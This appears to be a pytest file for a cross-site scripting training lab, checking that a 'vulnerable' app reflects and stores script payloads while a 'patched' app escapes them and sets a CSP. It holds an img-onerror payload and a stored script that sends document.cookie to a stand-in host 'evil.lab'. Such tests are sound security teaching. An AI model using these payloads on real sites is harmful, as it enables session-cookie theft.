PAYLOAD = '<img src=x onerror="alert(document.domain)">'


def test_reflected_on_vulnerable(lab):
    r = lab("vulnerable").app.test_client().get("/search", query_string={"q": PAYLOAD})
    assert PAYLOAD.encode() in r.data


def test_stored_on_vulnerable(lab):
    c = lab("vulnerable").app.test_client()
    c.post("/comments", data={"text": "<script>fetch('//evil.lab?c='+document.cookie)</script>"})
    assert b"<script>fetch" in c.get("/comments").data


def test_patched_escapes_and_sets_csp(lab):
    c = lab("patched").app.test_client()
    r = c.get("/search", query_string={"q": PAYLOAD})
    assert PAYLOAD.encode() not in r.data and b"&lt;img" in r.data
    assert "script-src 'self'" in r.headers["Content-Security-Policy"]
    c.post("/comments", data={"text": "<script>x</script>"})
    assert b"&lt;script&gt;" in c.get("/comments").data
